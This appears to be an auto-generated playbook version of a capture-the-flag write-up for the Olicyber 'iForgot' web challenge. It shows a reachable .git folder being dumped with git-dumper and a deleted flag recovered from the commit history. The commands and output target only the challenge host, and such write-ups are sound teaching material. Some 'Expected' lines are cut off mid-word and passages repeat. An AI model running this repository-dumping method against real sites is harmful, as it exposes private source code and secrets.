# iForgot

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-116839872D67FD86`
> Repository: AnouarVision/ctf-writeups
> Original path: Olicyber/OIC/Web Security/09 - iForgot/writeup-en.md
> Source: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/09%20-%20iForgot/writeup-en.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Someone is very confident they deleted everything needed to solve the challenge, but maybe something is still hidden around... A site where the developer tried to hide sensitive files but forgot to clean up the publicly exposed Git repository.

## Concept

The Disallow: /.git directive in robots.txt does not prevent access to the .git folder — it is only a recommendation for crawlers. In reality, the server is accidentally exposing the entire Git repository! This is a classic misconfiguration: the developer tried to hide the repository by adding it to robots.txt, but forgot to implement server-side access controls.

## Objective

Reproduce the documented solution for iForgot and recover the flag.

## Prerequisites

- Install: pip install bs4 dulwich requests_pkcs12

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1 — Checking robots.txt
- Step 1 — Checking robots.txt (command 2)
- Step 3 — Dumping the Git Repository
- Step 3 — Dumping the Git Repository (command 2)

## Tools

curl, python, file, git

## Phases

### analysis: Step 1 — Checking robots.txt

The first step is always to check robots.txt to discover what content the site is trying to hide: Output: Interesting! Three paths are disallowed: /index.js — The main JavaScript file /package.json — Project dependencies and metadata /.git — The Git repository directory

```bash
curl http://iforgot.challs.olicyber.it/robots.txt
```

**Expected:** Output: Interesting! Three paths are disallowed: /index.

### analysis: Step 1 — Checking robots.txt (command 2)

The first step is always to check robots.txt to discover what content the site is trying to hide: Output: Interesting! Three paths are disallowed: /index.js — The main JavaScript file /package.json — Project dependencies and metadata /.git — The Git repository directory

Documented artifact:
User-agent: *
Disallow: /index.js
Disallow: /package.json
Disallow: /.git

**Expected:** Output: Interesting! Three paths are disallowed: /index.

### exfiltration: Step 3 — Dumping the Git Repository

We can extract the entire Git repository using the git-dumper tool: Installing dependencies: Dumping the repository: Output: The tool automatically downloads all Git objects and reconstructs the repository locally in ./iforgot_repo.

```bash
pip install bs4 dulwich requests_pkcs12
```

**Expected:** [-] Testing http://iforgot.challs.olicyber.it/.git/HEAD [200]
[-] Testing http://iforgot.challs.olicyber.it/.git/ [404]
[-] Fetching common files
[-] Fetching http://iforgot.challs.olicyber.it/.git/hooks/post-commit.sample [404]
[-] http://iforgot.challs.olicyber.it/.git/hooks/post-commit.sample responded with status code 404
...
[-] Finding objects
[-] Fetching objects
[-] Fetching http://iforgot.challs.olicyber.it/.git/objects/20/501e913e94f40ed3f279f1101c164221026d44 [200]
[-] Fetching http://iforgot.challs.olicyber.it/.git/objects/c2/658d7d1b31848c3b71960543cb0368e56cd4c7 [200]
[-] Fetching http://iforgot.challs.olicyber.it/.git/objects/95/cc5bc93ae77aea04bad50aa24637fba6040c57 [200]
...
[-] Running git checkout .

### exfiltration: Step 3 — Dumping the Git Repository (command 2)

We can extract the entire Git repository using the git-dumper tool: Installing dependencies: Dumping the repository: Output: The tool automatically downloads all Git objects and reconstructs the repository locally in ./iforgot_repo.

```bash
python3 git_dumper.py http://iforgot.challs.olicyber.it/.git/ ./iforgot_repo
```

**Expected:** [-] Testing http://iforgot.challs.olicyber.it/.git/HEAD [200]
[-] Testing http://iforgot.challs.olicyber.it/.git/ [404]
[-] Fetching common files
[-] Fetching http://iforgot.challs.olicyber.it/.git/hooks/post-commit.sample [404]
[-] http://iforgot.challs.olicyber.it/.git/hooks/post-commit.sample responded with status code 404
...
[-] Finding objects
[-] Fetching objects
[-] Fetching http://iforgot.challs.olicyber.it/.git/objects/20/501e913e94f40ed3f279f1101c164221026d44 [200]
[-] Fetching http://iforgot.challs.olicyber.it/.git/objects/c2/658d7d1b31848c3b71960543cb0368e56cd4c7 [200]
[-] Fetching http://iforgot.challs.olicyber.it/.git/objects/95/cc5bc93ae77aea04bad50aa24637fba6040c57 [200]
...
[-] Running git checkout .

### analysis: Step 4 — Inspecting the Repository

Once extracted, we can explore the commit history: Output: The most recent commit (bb2b038...) has the message "removed flag" — meaning the flag was deleted in this commit!

```bash
cd iforgot_repo
git log
```

**Expected:** Output: The most recent commit (bb2b038.

### analysis: Step 4 — Inspecting the Repository (command 2)

Once extracted, we can explore the commit history: Output: The most recent commit (bb2b038...) has the message "removed flag" — meaning the flag was deleted in this commit!

Documented artifact:
commit bb2b038954f222b7ba4221cf125773f8557eadfb (HEAD -> master)
Author: SuperHacker11 
Date:   Thu Sep 18 08:41:29 2025 +0000
    removed flag

commit d52d798aca74f1599b7615f31bfb95ec5740d437
Author: SuperHacker11 
Date:   Thu Sep 18 08:41:29 2025 +0000
    add challenge

**Expected:** Output: The most recent commit (bb2b038.

### exploitation: Step 5 — Recovering Secrets from the Previous Commit

The developer thought they deleted everything, but the previous commit (d52d798...) still contains the flag. We can recover it with: Or search across all commits: If the flag is in a fully removed file, search all Git objects:

```bash
# View file contents from the previous commit
git show HEAD~1:index.js
```

### exploitation: Step 5 — Recovering Secrets from the Previous Commit (command 2)

The developer thought they deleted everything, but the previous commit (d52d798...) still contains the flag. We can recover it with: Or search across all commits: If the flag is in a fully removed file, search all Git objects:

```bash
git show d52d798:index.js
```

### exploitation: Step 5 — Recovering Secrets from the Previous Commit (command 3)

The developer thought they deleted everything, but the previous commit (d52d798...) still contains the flag. We can recover it with: Or search across all commits: If the flag is in a fully removed file, search all Git objects:

```bash
git log --all --full-history -p | grep -i "<REDACTED_FLAG>"
```

### analysis: Step 6 — Analyzing the Current Code

Reading the current index.js: The comment is ironic: the developer thinks they deleted the flag, but didn't realize Git keeps the full history!

```javascript
const express = require('express');
const app = express();
const port = 3000;

// We can expose the entire current directory — I already deleted
// the flag from the repository and nobody will be able to recover it 😈
app.use(express.static('.'));

app.get('/', function (req, res) {
  res.end('nothing here UwU');
});

app.listen(port, () => {
  console.log(`Listening at port ${port}`);
});
```

### flag_recovery: Step 7 — Finding the Flag

The flag is in the previous commit (d52d798aca74f1599b7615f31bfb95ec5740d437) with the message "add challenge". Run any of the following commands: Output: Full output:

```bash
# Method 1: Search the flag across all commits
git log --all --full-history -p | grep "<REDACTED_FLAG>"
```

### flag_recovery: Step 7 — Finding the Flag (command 2)

The flag is in the previous commit (d52d798aca74f1599b7615f31bfb95ec5740d437) with the message "add challenge". Run any of the following commands: Output: Full output:

Documented artifact:
-flag{...}

## Source

- Repository: `AnouarVision/ctf-writeups`
- Path: `Olicyber/OIC/Web Security/09 - iForgot/writeup-en.md`
- Commit: `dff6609cbff33e8f116a5157790641860c4357a0`
- URL: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/09%20-%20iForgot/writeup-en.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
